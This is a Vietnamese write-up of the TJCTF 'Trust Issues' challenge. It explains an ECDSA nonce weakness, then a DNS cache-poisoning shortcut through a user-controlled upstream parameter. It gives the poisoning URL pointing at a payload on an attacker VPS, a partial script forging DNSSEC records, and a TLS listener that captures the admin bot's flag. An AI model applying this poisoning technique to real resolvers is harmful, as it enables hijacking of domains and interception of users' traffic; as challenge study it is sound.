# 📝 WRITE-UP CTF: Trust Issues (TJCTF)

**Thể loại:** Crypto, Web, Network
**Mục tiêu:** Đánh cắp Flag từ Admin Bot đang duyệt web thông qua một DNS Resolver trung gian.

## 1. Phân tích lỗ hổng gốc: Ý đồ của tác giả (Cryptography)

Nếu nhìn vào thư mục `nameserver/app.py`, bạn sẽ thấy tác giả tự xây dựng cơ chế ký số DNSSEC sử dụng thuật toán đường cong elliptic (ECDSA) trên đường cong **SECP521R1** (độ dài 521 bits).

Lỗ hổng chết người nằm ở đoạn code sinh số ngẫu nhiên nonce (ephemeral key) `k` dùng để ký:
```python
    while True:
        k = secrets.randbits(512)
        ephemeral_private = ec.derive_private_key(k, ec.SECP521R1())
```
**Phân tích lỗi:**
Đường cong SECP521R1 yêu cầu số `k` phải có độ lớn xấp xỉ 521 bits. Tuy nhiên, hàm `secrets.randbits(512)` chỉ trả về một số tối đa 512 bits. Điều này có nghĩa là **9 bits cao nhất của số `k` luôn luôn bằng 0**.

Trong mật mã học ECDSA, việc lộ dù chỉ một vài bit của nonce `k` cũng dẫn đến lỗ hổng kinh điển có tên là **Hidden Number Problem (HNP)**. Cách giải chuẩn bài này (Intended Solution) là:
1. Gửi khoảng 70-80 truy vấn đến Nameserver để thu thập các chữ ký (RRSIG) khác nhau.
2. Xây dựng một ma trận Lattice (Mạng tinh thể).
3. Chạy thuật toán LLL / BKZ trên phần mềm SageMath để tìm ra KSK (Key Signing Key) và ZSK (Zone Signing Key) của tác giả.
4. Lấy key đó tự ký bản ghi DNS giả và đầu độc DNS Resolver.

**Tuy nhiên, làm Crypto mất rất nhiều thời gian. Chuyển sang Web xem có gì hay không!**

## 2. Tìm ra "Đường Tắt" (Cheese Path: DNS Cache Poisoning)

Chúng ta chuyển sự chú ý sang `dnsresolver/app.py`. Đây là ứng dụng mà ban tổ chức cho phép chúng ta tự khởi tạo Instance.

Nhìn vào chức năng tiếp nhận truy vấn, ta thấy có tính năng nhận biến `upstream` do người dùng tùy chọn:
```python
@app.route("/")
def resolve_route():
    ...
    globals()["UPSTREAM"] = request.args.get("upstream", "https://8.8.8.8/resolve")
```

Khi truy vấn DNS thất bại ở Cache, hàm `fetch_and_cache` sẽ được gọi để lấy thông tin từ Upstream:
```python
def fetch_and_cache(name, rrtype):
    response = dns_query(name, rrtype) # Gửi request đến UPSTREAM
    if response["Status"] != 0: return

    for rr in response.get("Answer", []):
        if rr["type"] == RRSIG:
            add_rrsig(rr) # Thêm vào Database
        else:
            add_record(rr) # Thêm vào Database
```

**BINGO! Lỗ hổng Logic (Cache Poisoning) ở đây:**
Hàm này mù quáng tin tưởng tuyệt đối vào kết quả trả về từ `Upstream`. Nó duyệt qua toàn bộ mảng `Answer` và nhét tất cả vào Database SQLite mà **KHÔNG HỀ KIỂM TRA** xem các bản ghi trả về có khớp với tên miền đang query (biến `name`) hay không!

👉 **Chiến thuật tối thượng:**
Chúng ta hoàn toàn KHÔNG CẦN giải toán Lattice để bẻ khóa ECDSA. Do Resolver không kiểm tra tính toàn vẹn của chuỗi niềm tin gốc (Trust Chain Root) nếu nó đã có trong Cache, ta có thể:
1. **Tự tạo** một bộ Public/Private Key ECDSA 521-bit của riêng mình.
2. **Tự tạo** chuỗi bản ghi giả (DS, DNSKEY, A, RRSIG) chỉa tên miền `trust-issues.tjc.tf` về IP máy tính của mình và tự ký bằng bộ key "nhà làm" kia.
3. Gói tất cả vào 1 file JSON độc hại.
4. Yêu cầu Resolver phân giải một domain lạ (vd: `exploit.com`), đồng thời trỏ biến `upstream` về file JSON của ta. Resolver sẽ ngây thơ tải về và lưu toàn bộ hệ thống "Key + Bản ghi DNS giả" vào Database của nó.

## 3. Các bước Khai thác Thực tế (Exploitation)

### Bước 1: Chuẩn bị Payload JSON
Sử dụng script Python để sinh cặp khóa P-521 mới, ký bản ghi `A` chứa địa chỉ Public IP của máy chủ hacker (VPS của ta) và in ra định dạng JSON khớp với hệ thống.

```python
import base64, hashlib, ipaddress, time
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives.asymmetric.utils import decode_dss_signature
from cryptography.hazmat.primitives import hashes

IP_HACKER = "Replace_your_IP_VPS_here"

# 1. Tự sinh ZSK và KSK giả
zsk_priv = ec.generate_private_key(ec.SECP521R1())
ksk_priv = ec.generate_private_key(ec.SECP521R1())

# 2. Tạo bản ghi DS
# 3. Ký bản ghi A bằng hashes.SHA512()
# (Chi tiết code bạn đã chạy thành công ở phần trước)
```
Kết quả ta thu được một file `payload.json` chứa đầy đủ đồ nghề để Override Cache.

### Bước 2: Bẫy DNS Resolver
Mở một server HTTP tĩnh trên VPS ở port 80 để host file `payload.json`.
Sau đó, ta kích hoạt bẫy bằng cách truy cập 1 URL duy nhất:
```text
https://dnsresolver-<ID>.tjc.tf/?name=exploit.com&type=A&upstream=http://Replace_your_IP_VPS_here/payload.json
```
Lúc này, DNS Resolver tải JSON về và bị đầu độc hoàn toàn. Nó giờ đây tin rằng `trust-issues.tjc.tf` thuộc về địa chỉ IP `Replace_your_IP_VPS_here` của chúng ta.

### Bước 3: Đón Cờ & Nỗi đau "Trust Issues"
Tưởng chừng đơn giản, ta chỉ cần mở Port 443 và nghe kết nối. Nhưng không, cái tên bài là **"Trust Issues"**!
Admin Bot dùng trình duyệt Headless Chrome. Khi truy cập vào `https://trust-issues.tjc.tf` (đã bị phân giải thành IP của ta), trình duyệt sẽ kiểm tra chứng chỉ SSL. Nếu dùng chứng chỉ tự ký (`openssl req -x509...`), Chrome sẽ mất niềm tin (Trust Issues), bắn ra lỗi `ERR_CERT_AUTHORITY_INVALID` và ngắt kết nối ngay lập tức!

Để chiến thắng sự khắt khe này, chúng ta lợi dụng **ZeroSSL** - một CA uy tín hiếm hoi cấp chứng chỉ hợp lệ cho **Địa chỉ IPv4 Public**.

1. Vào ZeroSSL tạo chứng chỉ cho IP `Replace_your_IP_VPS_here`.
2. Dùng Port 80 để host file `.txt` verify nhằm chứng minh quyền sở hữu IP.
3. Nhận về chứng chỉ Full Chain xịn xò (certificate + ca_bundle) và Private Key.

### Bước 4: Endgame
Chạy code Socket thu thập kết nối bằng chứng chỉ xịn:
```python
import socket, ssl

context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
context.load_cert_chain(certfile='./cert.pem', keyfile='./key.pem')

bindsocket = socket.socket()
bindsocket.bind(('0.0.0.0', 443))
bindsocket.listen(5)

newsocket, _ = bindsocket.accept()
conn = context.wrap_socket(newsocket, server_side=True)
print(conn.recv(4096).decode('utf-8'))
```
Gửi đường dẫn Resolver đã bị đầu độc cho Admin Bot. Bot gọi tới VPS, bắt tay TLS thành công và nhả Flag:
👉 `tjctf{trust_n0_on3_ev3r}`

---

**Kết luận:** Một bài CTF xuất sắc vì kết hợp được cả mảng Crypto cực khoai nhưng lại hở sườn ở khâu Logic mạng (DNS Cache). Bước chặn cuối cùng bắt ép dùng SSL Cert xịn cho IP chính là điểm nhấn chốt hạ tạo nên tên gọi của bài! 